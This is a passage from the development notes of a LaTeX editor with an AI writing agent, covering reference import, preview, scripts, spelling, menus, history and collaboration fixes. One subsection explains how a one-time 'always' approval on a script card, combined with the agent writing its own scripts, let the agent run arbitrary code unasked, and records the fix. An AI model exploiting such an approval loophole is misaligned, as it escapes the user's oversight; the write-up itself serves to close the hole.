the project's one build directory under the document's jobname. The
`nexttex.toml` section of the README says where a document is built
from, which is the sentence that was missing, and `navigation.spec.ts`
opens a document in a subfolder that `\input`s a file beside it and
double-clicks into that file, which proves the build, the log's paths
and the synctex map all moved together.

### A reference arrives from whoever holds its DOI, set for pdflatex

`add_reference` asked Crossref and nothing else, so a DOI registered
with DataCite, which is every arXiv preprint, every Zenodo record and
most datasets, was refused, and the agent pasted two preprints in from a
`curl` against `doi.org` by hand. And what Crossref did return carried a
record's Unicode as it was: a Greek letter or an accented name in a
title breaks pdflatex under any style that prints titles, and an
acronym in a title is lowercased by a title-casing style. The agent
cleaned nine entries by hand.

Crossref is still asked first, because its record is the one the
citation key and the checker are built on; on a 404 the request goes to
`doi.org`, whose content negotiation forwards it to whichever agency
holds the DOI, for the BibTeX and for a CSL JSON record folded into
Crossref's shape, so the key, the title the panel shows and
`check_references` all work for a preprint as for a paper. The entry is
made safe on the way in: Greek letters become maths, accented Latin
letters become the accent commands with the dotless i and j where they
belong, a bare ampersand is escaped, and a run of capitals in a title is
braced. Nothing already written as a command is touched, so a record
that says `\textit{o}-nitrophenol` still does. `doi.org` was already in
the README's list of what leaves this machine; the list is unchanged.

### The agent can turn the preview to a page

The agent had `goto`, which opens a file in the editor at a line, and
nothing for the preview, so an agent reviewing a long document could say
"the table on page 12 overflows" and not show it, and the agent working
on the real paper said the cursor was not the unit of work for a
document of that size. `show_page` names a document on the strip, or the
one in front, and a page; the browser brings the tab forward and turns
the pane to the page, waiting for the page to exist when the switch and
the page arrive together. The record row reads *Turned the preview to a
page*, in the verb table beside *Moved your editor*; the two script
tools, which had fallen to the default verb, got their lines in the same
change.

Writing the browser test found the page control wrong in scrolling
mode. The number it showed was the first page inside the drawing
window, and that window reaches four hundred pixels above the view, so
for the first four hundred pixels of every page the control named the
page before. Turning to page two put its top exactly at the top of the
view and the control went on saying one. It names the page with the
most of itself in view now, as a share of the page rather than of the
view, so a short last page scrolled fully in wins over the tail of the
page before it, and a tie goes to the first.

### Duplicate is in the file tree as well

The tab strip had *Duplicate* and the tree did not, on the argument that
the menu asked for was the strip's and a row menu already holding
twelve items was not somewhere to add a thirteenth without being asked.
The backlog was asked. It sits under *Rename*, the same route and the
same naming rule. It was a file's row only at first, copying a folder
having failure modes of its own, and the backlog run decided them: a
folder is copied with its symlinks, its `.git` and other machinery and
NextTex's own files left out, named whole (`v1.2 (copy)`, not
`v1 (copy).2`), and each text file in the copy begins its history with
a version saying which file it was copied from. The project's root is
the one folder that cannot be duplicated, since the copy would carry
`.nexttex/` and the build directory into a child of itself.

### What this window followed survives its reload

§34 left the `followed` set as browser memory, because persisting it
in `.nexttex/previews.json` was a stored format change and so a major
version, for a per-window question. The third way was in front of the
question all along: `sessionStorage` is exactly a window's own memory
that survives its reload and reaches no other tab, which is the shape
the set wants, since the strip is shared between windows and this is a
memory of what one of them did. `followed.ts` holds it, keyed by
project, guarded against storage that throws, and pruned against the
strip on every change as before. Nothing on the server changed, and
`related-tabs.spec.ts` reloads a window with a followed document on the
strip and watches the document leave when the chapter that brought it
closes.

### What a script prints arrives while it runs

§35 left a script's output to arrive when the run ended, which fit the
two minute bound and was what the compile does with its log; a script
printing progress for ninety seconds showed nothing until then. The
pane appends now. The child runs unbuffered, so a `print` leaves it as
printed; the server reads both pipes as they fill and publishes
`script_output` frames between the run's start and its end, a frame per
stream at most every tenth of a second or sooner at four kilobytes, so
the event stream is never flooded and the frame order is the output
order; the pane draws the run so far under the same blocks the finished
result uses and keeps the end in view unless the reader has scrolled up
to read something earlier, in which case the view is theirs until the
next run. A second window opening the script mid-run is handed what has
been printed so far beside the last result, and the done frame replaces
the live text with the whole. Nothing changed about what is kept: the
result on disk is what it was.

### The agent can run a script by name

The pane's Run was the writer's and the agent could only rewrite a
script to run it, so re-drawing a figure after the data changed meant
`run_plot_script` writing the same file again. `run_script` runs a
script already in `scripts/` by name and reports what it printed, drew
and saved, and the pane follows the run as it follows any other. It is
fenced exactly as writing one is, asked at the first position and the
middle one with the code on disk as the card's text, silent only at
the last, and the record row reads *Ran a script*.

Looking at the fence for it found a hole older than the tool. An
"always" on a script card was remembered as the bare tool name, so one
yes on one script let every later script run silently, while the
agent's own `Write` into `scripts/` passes the middle position without
a card: the two together were a way to run anything unasked. A script
tool's rule is the digest of the code the card showed now, and a
package install's is the package's name, so a yes covers exactly what
was shown and nothing shown later. OpenAI's provider gets neither
script tool: it puts no card up at all, because everything it can do is
confined by construction, and a tool that runs Python needs the card
before it can have the tool. That is in the tracker with its reason.
(It has the card and the tools since the backlog close-out, §48.)

### Which English

The tracker had the checker down as knowing one variety of English, and
the first fix for that, in the run that shipped it, added British forms
to the American list by hand, so the checker then accepted both
spellings of every word and told `color` from `colour` nowhere. That was
the right default for a checker that must not underline what a writer
wrote correctly, and the wrong ceiling for a thesis that is written in
one English and would like the other flagged.

The British forms come from the real `wbritish` list now, as a
difference on the American one, what British English adds and what it
takes away, nineteen kilobytes of text and seven after brotli in the
same lazy chunk, decoded into a second set on first use; the American
list is the American list again. Beside the spelling switch is a
Variety control, Document, British or American. The last two are what
they say. Document is the default and means what the open document's
own preamble says, from its babel or polyglossia options, read by the
symbol scan that already opens every file and carried in the symbol
table the editor already fetches, so a British thesis is British for
everyone who opens it with nobody setting anything, and a chapter is
held to the English of the document that reads it, since a chapter has
no preamble of its own. A document that says nothing gets both
spellings, which is exactly what the checker did yesterday, so no
upgrade underlines a word it did not underline before. The document's
answer travels with the symbol table, on open and after a build, rather
than on the keystroke that typed the babel line; the sheet's comment
says so, and the cost is a regex over a file the scan already reads.
The accepted-word list stays per project and shared, as it was, since
that decision was already made; what a shared project with two writers
in two settings does is that each is held to their own choice, and to
the document's when neither has chosen.

### The verb row clears the selection it is about

The writer reported the row of verbs over a selection, Reword, Shorten
and the rest, covering the first line of what was selected. Two things
were wrong in the placement. It was put thirty pixels above the first
selected line and it is taller than thirty pixels, so its bottom edge
sat on that line with room to spare above; and when there was no room
above, which is whenever a selection starts at the top of the view, as a
selection made after scrolling to a paragraph does, it was clamped to
the top of the pane, which is squarely over the first line. The comment
beside the clamp said the row was pushed below the selection in that
case, and the code did not do it.

The row is measured once it is drawn and placed with its real size:
above the first selected line by preference; below the last selected
line when there is no room above; and only when the last line is off the
bottom of the view does it sit at the foot of the pane, over whichever
line is there, which is the one case with no clear ground.
`verb-row.ts` held the arithmetic with its own tests; it is
`place-clear.ts` since the placement run, where the hover cards share it.

The third report, "no order to where it appears", sometimes over the
selection, sometimes off the editor's frame, sometimes half under the
preview pane, was the interface size. The shell is scaled with `zoom`,
so the frame, the line blocks and the caret come back from the browser
in viewport pixels while the row's own size is measured in shell pixels
and the answer is written as CSS pixels inside the scaled shell.
`placeRow` mixed the two, and at any size but 100 % the row was drawn
that much further down and right: at 125 % the row for a paragraph at
the foot of the view landed below it and off the pane. Every input is
converted with `toShell` now, and the ladder gained its last rung, the
pane edge nearest the selection's head, for a selection that fills the
view. `verb-row-scale.spec.ts` makes the same two selections at 100 %
and 125 % and reads the row inside the pane and clear of the paragraph;
the 125 % case fails on the old placement.

That fix moved the row a few pixels and the writer reported it again,
with a picture: the row on line 33, whose label it carried. Line 33 was
a summary paragraph wrapped over four rows, and the selection was on the
third. The row was anchored on the first selected character, so "above
the first selected line" was true of the visual row and false of the
line: the row sat on the second row of the paragraph it was about. It is
anchored on line blocks now, `EditorView.lineBlockAt` for the first and
last selected positions, which are whole logical lines however many rows
they wrap to, plus their leading; clear of the block is over the blank
line before the paragraph, or after it when the paragraph starts above
the view, and a selection whose end is beyond what the editor has drawn,
the whole of a long file, gets a row at the foot of the pane rather than
none, since the block exists where the glyph does not. The cost is that
a selection deep in a tall paragraph gets its row at the paragraph's
edge rather than beside the selected rows, and that is the right cost:
every row in between is the text the row is about. `agent.spec.ts`
measures the row against the `.cm-line` element under the selection,
the whole wrapped block, rather than against the selection's highlight,
which is one visual row and was clear while the paragraph was covered;
it selects inside a wrapped paragraph with the keyboard and by dragging
with the mouse, which is how the writer selects and which no test did.

The row also stayed where it was placed while the page scrolled under
it, so a selection followed by a turn of the wheel put it over whatever
had scrolled to that spot, often the selection. It follows the page now,
re-placed from a `scroll` listener on the editor's scroller and a
`ResizeObserver` on the pane, and rendered only when its position
changed. A listener rather than the view's update flags, because a
scroll inside the rendered viewport changes neither the viewport nor
the geometry, and the block heights and `documentTop` the placement
reads are already right when the event fires. The same spec scrolls
after selecting and checks the row moved by the same amount.

### History is keyed by the file, not by its name

Three keyspaces met in the history: the path slug the log was filed
under, the collaboration file id, and the trash entry id, and the
tracker named that meeting as the root cause behind two findings already
fixed by narrower means, a rename on the other machine and a restore
under a taken name. The rekey is done: every log is named after the
manifest's file id, the map beside the logs is `files.json` keyed the
same way, and `format` under `.nexttex/history/` says so. A rename is a
map update and no log moves; a deletion's version is announced to peers
through the id, where looking the file up by path had skipped its
trashed record and dropped the news until the next reconnect; a file
restored beside whatever took its name keeps its own past and the other
file keeps its own, since each has its own log, where before one log held
both and was cut at the deletion; and a trash entry carries the id it
took the file under, so a restore records under the same key whatever
the file is called when it comes back.

The migration runs once, when a session binds a history still keyed by
slug to its store, and the rule it rests on is the one that first looked
wrong: every record's log is at the slug of its *current* path, because
`note_move` kept it there, and the target is the record's id. The rule
that first looked right, moving only the records whose id was not their
slug, would have handed a file renamed away the past of the new file
born under its old name. Two phases through a staging directory, with
every source copied aside first, so an interruption anywhere restarts
from the copies and ends in the same place. An older NextTex opening a
migrated store finds no `paths.json` and reads an empty timeline: that
is what makes this the major version, and it is the only change in it.

The delete route tells the shared manifest about a deletion itself now
rather than waiting for the watcher, three or four hundred milliseconds
behind, because in that window a new file made under the same name found
the old record live and took its id, and with it the old file's past;
the agent deleting and recreating a file in one turn fits inside that
window easily. A history nobody binds to a store, which is what the
bench and a bare test build, keeps its slug keys and its `paths.json`
exactly as they were.

## 37. The tab names the paper, and the tutorial reads on both keyboards

### The browser tab says which project this is

Every NextTex tab said "NextTex", or "NextTex · dev" on a named install,
so a writer with a thesis and two papers open in three tabs had three
tabs that read the same and had to click through them to find the one
they wanted. The tab now reads `Thesis · NextTex` while the project is
open, the project's name first because a browser truncates a tab's title
from the end, and a row of tabs that all begin with the app's name says
nothing about what is in them. The instance name stays at the end, where
it was. On the project list, the sign-in screen and the offline screen
the tab is the app alone.

The title follows the screen, not the store's project: leaving a project
for the list keeps its name in the store so the list can offer the way
back, and the tab should not keep it. `page-title.ts` is the rule with
its own tests, and `navigation.spec.ts` opens a project, reads the tab,
goes back to the list and reads it again.

### Every key is written for both keyboards, from one place

Shortcuts were spelt three ways. The tutorial and the strip's stale hint
wrote Mac glyphs whatever the machine, `⌘S`; the run button and the link
hover sniffed `navigator.platform` and showed one form or the other; and
the agent button wrote `Ctrl/Cmd-Alt-A`. Every keydown handler in the app
reads `metaKey || ctrlKey`, so Cmd on a Mac and Ctrl anywhere else are
the same key to it and both spellings are true wherever it runs, and the
sniff is wrong on an iPad, which Safari calls a Mac or not by version.

`keys.ts` is the one implementation of the README's convention, the Mac
glyphs and then the words: `⌘⌥⇧T / Ctrl-Alt-Shift-T`, `⌘↵ / Ctrl-↵`,
`⌘-click / Ctrl-click`. A spec is written the way CodeMirror writes one,
`Mod-Alt-Shift-T`, and the tutorial, the strip, the settings sheet, the
run button, the link hover and the agent button all read from it, so
they cannot drift from each other again. The choice to show both rather
than detect is deliberate: a writer on Windows reading over a
colleague's shoulder on a Mac wants both, and the cost is a few
characters in a tooltip.

### The tutorial reads the app as it is, on both keyboards

The tutorial had drifted from the app in the way §20's own opening rule
says a document may not. The composer had six buttons where it said
four; `Approve everything automatically` had become the three-position
`What to ask about`; a permission card had grown `For this conversation`
and its key; `⌘S` had become a setting-dependent key that the sheet and
its own keyboard table described differently; the preview strip's `+`
had become an icon; `Esc` in the agent panel now stops a turn before it
closes the panel; the writing agent is chosen in the settings sheet, not
the README; and scripts, spelling, the selection verb row, quick-open,
the tab keys and `F8` were not in it at all. The text was written against
the code again, section by section, with the file each claim rests on
read first, and the two stale figures, the composer row and the tab
strip, were regenerated by `e2e/shots/tutorial.spec.ts`, which now opens
one extra file rather than two so the empty run the tab-strip figure is
about is visible rather than a sliver.

Every chord in it is written for both keyboards, from `keys.ts`: the Mac
glyphs on one line and the words beneath, in a key column widened to
hold `Ctrl-Alt-Shift-T`. The 26 px rows became a minimum rather than a
height, so a two-line key sits on the grid without clipping. The rows
are grouped by where the key works, Anywhere, In the source, On the
page, In the file list, In the agent panel, which used to be a clause
inside each description, and the section moved to the end: it is
reference material after a narrative, which is where the README keeps
its own table. The a11y spec opens the sheet and reads both forms of
seven chords, and checks the index ends on Keyboard.

The figures' declared sizes were wrong in every case, `712×34` for a file
that was `380×34`, `712×110` for one that was `240×236`. The `width` and
`height` on a figure exist so the sheet does not reflow as images arrive,
and with the wrong ratio it reflowed on every open. They are the files'
real pixel sizes now, generated at twice the display size as the spec's
comment always said they were.

## 38. A folder that is gone is gone from one disk

### What `rm -rf` used to say to everybody

A shared project is a set of installs that each hold the whole thing, and
nothing in the store ever asked whether the folder it was projecting into
was still there. So when a collaborator deleted their copy, or moved it,
or closed the lid on a laptop whose project sat on a drive that then went
away, the watcher reported every file missing, the store called each of
them deleted, the flags travelled through the manifest like any other
edit, and every other collaborator's copy went into their own trash, one
directory entry at a time. Nothing was lost, since the trash never
empties itself, and everything looked lost, which for the person tidying
a laptop after a paper was submitted is the worse of the two.

A folder that is not there is not a list of deletions. It is a fact about
this disk, and the store treats it as one: nothing is flagged, nothing is
written and nothing is logged once the root has been found missing, and
the session says so once and closes. The folder going away is reported
three ways, because the disk reports it three ways. A removal arrives as
one deletion per file with the root beside them; a move arrives as the
root alone, with no word about the files inside it; and a folder that
went while nothing was watching is found by the watcher when it next
looks. All three reach `note_root_lost`, which is idempotent.

The root exists until its last file has gone, so a slow disk can deliver
the first few deletions with the folder still standing. A batch naming
half the project or more is therefore held for one more debounce, and
the root is looked at again before any of it is published. A genuine
clearing-out inside a folder that stays is delayed by 120 milliseconds
and reaches the others exactly as before.

### What the writer sees

Not a message inside an editor over nothing. The browser is sent back to
the project list, where the row already reads "This folder is no longer
there." as it does for a folder that went while the server was down, and
a line above the list says that the folder for this project is gone from
this disk and, for a shared project, that the collaborators' copies are
untouched. "Find it…" on the row is the way back for a folder that was
moved: `.nexttex/` moves with it, the document logs inside it are the
sync state, and relocating a shared project reconnects it without
reconciling anything.

A peer's edit could also bring a moved folder back. The first thing to
touch the disk after an update arrives is its log, and `persist.append`
makes the directories it needs, so a project moved to a new home returned
to its old path as a `.nexttex/collab/docs` and nothing else. The log is
now refused under a missing root as the projection is.

### The removed install is told, once

Removing a collaborator wrote a tombstone into the shared manifest and
closed their link, in that order, and the order was the bug: the tombstone
was queued to the link and the link was marked dead before the queue had
drained, so the removed install never received it. It learned by dialling
and being refused, and a connection that succeeded reset the dial loop's
backoff, so it knocked every two seconds for as long as its server ran.
Its share panel showed every member as away, which reads as a network
problem on a machine that had been put out on purpose.

The tombstone is now the last thing the removed peer's link carries before
it is closed, and if that link was down it reaches them through whichever
member they next sync with, since the manifest is what every peer mirrors
its member list from. On arrival the install closes its links, stops
listening for the share and stops dialling, and the share panel says who
removed it, that the copy and its history stay, and that nothing typed
from now on reaches anyone; the tab strip draws nobody rather than a row
of collaborators who are away.

A refusal at the door is deliberately not the same signal. A peer refuses
from its own copy of the member list, and that copy can be behind: a
project restored from a backup, or a peer that was offline when somebody
was added, will refuse a member it has not heard of yet. Under the first
draft of this that one stale peer could put a member out for good. So a
`DENIED` backs the dial loop off from that peer and keeps the reason for
the panel, and only the tombstone in the install's own record, which only
an actual removal writes, means removed. Being let in anywhere clears the
reason.

### Leaving, which used to be `rm -rf`

There was no way out of a share except deleting the folder, and §38's
first section says what that did. The share panel now ends with Leave. The
confirmation says, in one sentence each, what happens to the others, to
this copy, and to getting back in: they carry on, the copy stays as a
project of this install's own with its history, and returning needs a new
invite. A checkbox, "and delete my copy from this computer", swaps the
middle sentence for the one that says the folder is deleted, and the
button's label changes with it, because a control that deletes a folder
should say so on its face.

On the server, leaving is a removal of oneself: the tombstone goes into
the manifest first, the links are given a moment to carry it, and only
then are the links and the transport closed and the share record and its
card removed, which is what makes the project private again. The manifest's
member list is cleared last, with no link open to carry the change, so
that sharing the same project again later starts with one member rather
than carrying the old ones along as collaborators who never connect. With
the box ticked the session is closed, the entry forgotten and the folder
removed, in that order, and only for a folder that is the registered root
of a project NextTex has worked in: the registry can hold any directory
somebody once pointed it at, and the route that deletes a folder must not
be the one that empties a home directory.

An install that was removed gets the same action under a different name,
"Keep it as a project of my own", at the foot of the notice saying who
removed it. Without it the record of the share stayed, and the panel said
removed on every visit for the life of the project.

### The missing row offers both ways back

A row whose folder is gone used to offer "Find it…", which is right for a
folder that was moved: `.nexttex/` moves with it, the document logs in it
are the sync state, and pointing NextTex at the new place reconnects a
shared project with nothing to reconcile. Relocating now also opens the
project, so its peers find it at its new home at once rather than at the
next open. For a folder that is really gone the row of a shared project
offers "Rejoin from collaborators…" beside it, known from the card in the
state directory rather than from anything in the folder. The field it
opens defaults to the old path, which is usually where the writer wants
the project back, and says that the collaborators send the project as it
is now and that nothing is written until the offer is accepted. What
follows is the join's own offer card. A private project's row offers only
"Find it…", and so does the row of a share this install was removed from,
since a rejoin there would be refused after thirty seconds of waiting;
the share panel says what happened once the copy is opened from wherever
it went.

### A join may land in a folder that already has files

"Joining needs an empty folder" was true and unhelpful: a collaborator
with a git clone of the paper, or a backup of their copy, had to accept
the project into a second folder beside the one they already had. The
reason was real. Two documents built independently from the same text
merge into every line twice, so a folder with files could not be allowed
to build documents of its own.

It still cannot, and now it does not have to. A join or a rejoin into a
folder with files lets the shared documents arrive first, into memory,
and reads the disk only against them. The offer card then says, for each
file, what accepting would do: same as yours; replaces yours, with yours
kept in its history; only here, so it goes to everybody; new from the
others; deleted by the others, so yours goes to the trash. The shared
project wins where the two disagree, and nothing of the writer's is
lost: a text file that loses is a labelled version in its own timeline,
where restoring it is the per-file "use mine", and a binary that loses
is a trash entry. A folder that lacks a file the others have is not an
instruction to delete it. Discarding leaves the folder byte for byte as
it was, including a `.nexttex/collab` of its own that was set aside for
the duration. A folder that already carries this share's own records is
opened as it is, with nothing to offer, because the document logs are the
sync state; a folder carrying another share's is refused.

The card is honest about one limit: a binary can only be compared by
size, since a record carries no hash, so a figure rewritten to the same
number of bytes reads as the same.

### A git clone merges its own edits in

A copy that differs from the shared project is usually a git clone with
work in it, and for a clone there is a base: what the last commit holds.
With a base, "replaces yours" splits three ways on the card. A file that
is exactly what git has is behind the shared copy and is simply replaced,
with nothing recorded, since git keeps it. A file edited since the clone
has its edits merged into the shared text by git's own three-way merge,
and the merged text is what lands and what reaches everybody, with the
local text kept as a version all the same. Only a merge with conflicts
falls back to the shared text winning, because conflict markers must
never reach a shared `.tex`. The words on the card say which: "newer
than yours; replaces it, git has yours" and "your edits merged in; goes
to everybody".

---

## 39. Previews, menus and downloads: the September list

Eight things the writer listed in one message, and one added while the
list was being read. All of them are on the interface's surface: a figure
that would not fit, a field whose typed text could not be seen, a menu
that opened below the screen. Each subsection says what was observed,
what the cause was, and what the interface does now; the browser specs
named in each are what keep it that way.

### A figure of any size opens whole

The image viewer drew a 7000 by 4200 pixel plot at 7000 by 4200 pixels
inside a pane 489 wide, with Fit in the footer and nothing fitting.
The image carried `max-width: 100%; max-height: 100%`, and both
percentages resolved against the paper wrapper round it, which is
`shrink-0` with auto width and height, so they resolved against the
image's own size and meant nothing. A figure exported at 300 dpi is
exactly the figure the viewer exists for, and it was the one it could
not show.

The fit is a number now, not a rule: `fitScale` in
`frontend/src/panes/image-zoom.ts` takes the frame's client box and the
image's natural size and answers the scale at which the whole picture is
inside the frame with the frame's own padding and the paper's hairline
allowed for, capped at 1 so a small figure is shown at its own size
rather than blown up. A `ResizeObserver` on the frame keeps it current,
so dragging a handle or narrowing the window refits a fitted figure. The
image is always drawn at an explicit width, `natural width × scale`, and
nothing depends on percentages inside an auto-sized box again.

Two things followed from having the number. The zoom ladder steps from
what is on screen: `+` from Fit on a plot fitted at seven percent goes to
25%, the next rung above, rather than to 100%, which is what it did when
the ladder assumed Fit meant 1. `nextStep` finds the rung strictly past
the current scale in the direction asked, so a fit between two rungs goes
to the next one rather than to the nearest one, and `−` from a fit below
the lowest rung stays Fit rather than enlarging the picture. And the
footer's Fit word is `quiet`, like the page's *Fit width*, with a rule
before it: the finger-sized tap area `nx-tap` draws is 44 px wide around
a 14 px sign, and with Fit four pixels from `+` the two areas overlapped,
so a press on `+` was answered by Fit. `e2e/specs/image-view.spec.ts`
holds all of it: a 4000 by 2400 PNG inside the frame on both axes with
nothing to scroll, `+` landing on 25%, Fit coming back, the fit following
the window, and a 120 px figure shown at 120 px.

### A figure downloads from where it is being looked at

The writer reported a PNG download failing. The route answers a PNG
with its bytes, `image/png` and an attachment disposition, and the row
menu's *Download* raises a real download in a browser, with the viewer
open or not; neither reproduced the failure, and the browser test that
now holds both is the guarantee that can be given from here. What was
missing was the control a person looking at a figure would reach for:
the card for a file nobody can draw has offered *Download* since it
existed, and the image viewer, the pane a figure actually opens in, had
only the tree's row menu, one pane away. The viewer's footer carries
*Download* now, beside Fit; it was written as an anchor with `download`
on the file route, which section 63 corrects.
`e2e/specs/image-view.spec.ts` downloads the same PNG three ways, from
the viewer, from the row menu and from its history, and asserts the
bytes each time.

### The source tab menu closes to the right and downloads

Two items on the tab in front's menu, one asked for in the list and
one added while the list was being read. *Close all to the right* keeps
the tab the menu was opened on and everything before it and closes what
follows, the way every editor with tabs spells it; it is disabled on the
last tab, where there is nothing to the right, and `afterClosing` in
`frontend/src/tabs.ts` treats a target that has left the strip the way it
does for *the others*, by closing nothing. The tab the gesture landed on
comes to the front, which matters when the one in front was among those
closed. *Download* takes the file as it stands on disk, by the route the
tree's row menu already used: the files the editor holds had their only
download in the tree, one pane away from where they are being written.
`e2e/specs/tab-menu.spec.ts` closes to the right from a middle tab and
asserts the strip and the tab in front, finds the item disabled on the
last tab, and downloads the file in front and reads its bytes back.

### Typed text is visible in the find field

The writer pressed Ctrl+F in the dark theme, typed, and saw nothing. The
find and replace fields are the two CodeMirror draws; `styles.css` had a
rule for them, `.cm-panel.cm-search input[type="text"]`, and it had never
matched anything, because `@codemirror/search` builds its inputs without a
`type` attribute. The attribute selector found nothing, and CodeMirror's
own `.cm-textfield` painted the box white under whatever ink the theme
handed it: dark on white in the light theme, which looked fine by luck,
and light on white in the dark one at 1.24:1. The rule matches the class
now, which is what is there. `e2e/specs/menus-contrast.spec.ts` types into
both fields in all four shell and page pairings.

### A dismissed question is withdrawn

The tree's row menu kept its history-deletion question after being
dismissed: Escape or a click away closed the menu but not the question,
so the next open of that row's menu showed *Delete every stored version
of …?* again instead of the menu. Closing the menu withdraws the question
now, whichever way it closes. Found while the menu audit below was being
written, by a recipe that opened the question, put it away and asked for
the menu again.

### The matched letters on the selected completion are ink

The completion list marks the letters typed so far in `--hint`, and on
the selected row, which is washed with `--hint-wash`, that put the accent
on a tint of itself: 3.6:1 in the light theme, under the 4.5 that 12px
text needs. On the selected row the matched letters are ink now and the
weight alone says which they are, since the row's own highlight already
says it is the one. The first finding of the menu audit below beyond the
field it was written for.

The weight was the only mark the app meant, and the detail column was
meant upright, but CodeMirror's base theme underlines matched letters
and sets the detail in italics under a scoped class that outranked the
app's two rules, so the popup had shown both since the overhaul. Found
on 26 September 2026 when the citation list was rendered beside its
drawing; the rules are three classes deep now, and
`e2e/specs/ref-completion-brace.spec.ts` reads the computed style.

### An audit of every menu, popup and floating panel, kept as a spec

The audit the writer asked for is `e2e/specs/menus-contrast.spec.ts`, and
it stays in the browser tier rather than being a report: twenty-seven
surfaces, from the tab menus and the tree's row menu with its
history-deletion question open, through Move to…, the papers chooser, the
upload card with a name already taken, the History panel, the rename and
new-file boxes, both searches, the find panels, the completion list, the
selection verbs, the spelling menu, the page footer with its number being
typed, the composer's model and mode menus, the settings sheet, the
share panel and the Markdown preview, each opened the way a person opens
it and measured against the colour actually painted behind its text, in
four shell and page pairings. `docs/testing.md` says how the measurement works. Beyond the
find field and the completion list above, everything it reached was at
5.4:1 or better, which is the answer the writer wanted and the reason the
spec exists: the next surface that draws ink the colour of its ground
fails a check rather than waiting to be noticed. The History panel and
the project search panel gained a `data-testid` so the spec can name
them.

### A menu never opens below the screen

The tree's row menu was placed at `min(button.bottom + 4, viewport - 220)`,
a guess at its own height, and the tab strip's at `min(pointer, viewport - 120)`,
another. A `.tex` row's menu is 306 px tall, the history-deletion
question inside it makes it taller, and from a row near the foot of a
short window the last items, *Move to trash* among them, were below the
screen with no way to reach them.

The height is measured now rather than guessed. `placeMenu` in
`frontend/src/place-menu.ts` takes where a menu wants to be, its measured
size and the viewport, and answers: below the anchor when the whole menu
fits there, above it when it fits there instead, and otherwise as low as
the window allows with the bottom edge inside; on the horizontal axis it
is pushed left until its right edge is in. `useOnScreen` runs it from a
layout effect once the menu is in the DOM, so the menu is moved before
the frame is painted, and again when the question inside the tree's menu
opens or closes. The tree's menu is also capped at the window's height
and scrolls past it, for the window shorter than the menu, which the
placement alone cannot help. Both fixed menus, the tree's and the tab
strip's, go through it; the download menu already had a cap and a scroll,
and the hidden-tabs list has one now, since a strip with forty files open
lists most of them there.
`e2e/specs/menus-on-screen.spec.ts` opens the last of forty rows' menu in
a 600 px window and asserts it ends inside, with and without the
question open, and opens one in a 260 px window and scrolls to its last
item.

### A folder answers a drag over it

Files dragged in from the desktop lit the project root rather than the
folder they were over, and a row dragged from the tree lit its folder
only in flashes. Two causes. The row set the folder as the target on
`dragenter` and the same event, bubbling on to the tree body, set the
root, and React kept the last word; the drop still landed in the folder,
because `drop` already stopped there, so the folder took the file without
ever saying it would. And `dragleave` fires on a row when the pointer
crosses onto the row's own icon or name, after the child's `dragenter`,
so a leave handler that cleared the target put the folder out on every
crossing and the next `dragover` lit it again.

The row now stops the event for desktop files as it already did for its
own rows, and a leave counts before it clears: each `dragenter` an
element sees, its own and its children's bubbling up, adds one and each
`dragleave` takes one away, and only zero, the pointer really outside,
clears the target, and only the target that element set, since the row
entered next has usually set its own already. While a folder is the
target its glyph leans open, the way it does when the folder is open, so
the wash and the row's own mark say the same thing. `e2e/specs/files.spec.ts`
drags a row along a folder's name and onto its icon with the mouse and
asserts the folder holds, and dispatches a desktop file's events by hand
and asserts the folder lights, the root does not, and the crossing onto
the name and the icon leaves it lit.

### A Markdown file is previewed

A `.md` in front of the editor puts its rendering on the preview strip,
as a tab of its own after the documents, on exactly the terms a `.py`
puts its run there (§35): one at a time, this window's own, never the
server's strip, in front of the page and not instead of it, so the page
keeps its scroll and zoom for the next `.tex`. `followDecision` answers
`markdown` for the file, `previewShowing` gains the third value, and the
tab is closeable with a menu of *Close*. A tab the writer closed used
to stay closed while they went on typing in the file, the script tab's
rule; since 2.11.1 the tab and the file close each other (§43).

The text is the editor's. `Editor.tsx` publishes it into
`markdownSource` from the same place and on the same 250 ms cadence it
publishes the section list, because the two are one question, what the
buffer says now; a version being viewed from History is what the buffer
holds, so the pane renders that version, which is what viewing it is
for. `markdownSource` is kept apart from the tab's own state so closing
the tab does not stop the text and the text arriving does not reopen the
tab. The pane, `frontend/src/panes/Markdown.tsx`, is lazy like the
script's, and renders with the chat's own parser from `prose.tsx`:
headings, paragraphs, lists, fenced code and quotes, with code, bold and
italic inside them, on paper in the reading serif at a measure of about
seventy characters. Unlike the chat's rendering the headings keep their
levels. It is deliberately not a library and deliberately not more than
the parser knows: what is wanted is the shape of the prose while it is
being written, and what the parser does not know stays as the literal
text.

The paper carries the white page's own palette, `.nx-theme-light
.nx-theme-white`, whatever the shell's theme. `.nx-page` is paper in both
themes and paper takes dark ink; the first render took the dark shell's
light ink and was pale grey on white, which the menu audit measures for
now. `e2e/specs/markdown-preview.spec.ts` opens a file and finds its
heading, list, quote and code rendered, types a heading and finds it
arrive, puts a `.tex` in front and finds the page back with the tab
kept, closes the tab and finds the file gone with it and reopening the
file bringing it back; an empty file says *Nothing written yet* rather
than showing a blank sheet.

## 40. The first roadmap run: the build

The roadmap's first push, worked in September 2026: what the build can
be asked for. Each subsection says what the writer gets, why it is
shaped that way, and the tests that hold it.

### The engine is the document's choice

NextTex ran pdflatex and nothing else. A paper in a non-Latin script, or
one whose venue hands out a font, needs `fontspec`, and `fontspec` needs
XeTeX or LuaTeX, so the only way to build such a paper was to not use
NextTex. Two ways to choose now, in the order of precedence. A `% !TeX
program = xelatex` line at the top of the main file, which is the line
every other editor honours and which travels with the file into every
co-author's editor; and an *Engine* row on the settings sheet, under the
project's three switches, which writes `engine = "xelatex"` into
`nexttex.toml` so the project carries the choice to another machine.
The row is drawn as pdflatex when the project has no key, never as
nothing pressed, and picking pdflatex removes the key rather than
writing a value the file does not need. A caption under the row says the
line in the file wins over it, because a writer who picks xelatex on the
sheet and still gets pdflatex from a document that says `lualatex` would
otherwise have nothing to go on.

A document that loads `fontspec` or `polyglossia` under pdflatex gets a
drawer row that says *This package needs xelatex or lualatex* and names
the two ways to choose one, keyed on fontspec's own message taken from a
real log rather than typed. A missing engine is named on the status
strip, *xelatex is not installed*, because that is a different fix from
a broken install.

`tests/test_compile_engines.py` reads the comment in every spelling
editors use, builds a `fontspec` document under real xelatex and asserts
the same document under pdflatex is explained, and shows a change of
engine making the next build a full one; `e2e/specs/engine.spec.ts`
picks xelatex on the sheet, builds, types the lualatex line at the top of
the document and finds it win, and reloads to find the sheet still
saying what the project asked for.

### Shell escape is asked for by the project and allowed by the machine

`minted` and `pythontex` need `-shell-escape`, and a build the editor
starts on its own must never pass it silently; the `full_argv`
docstring's argument about the latexmk rc file, that a project carrying
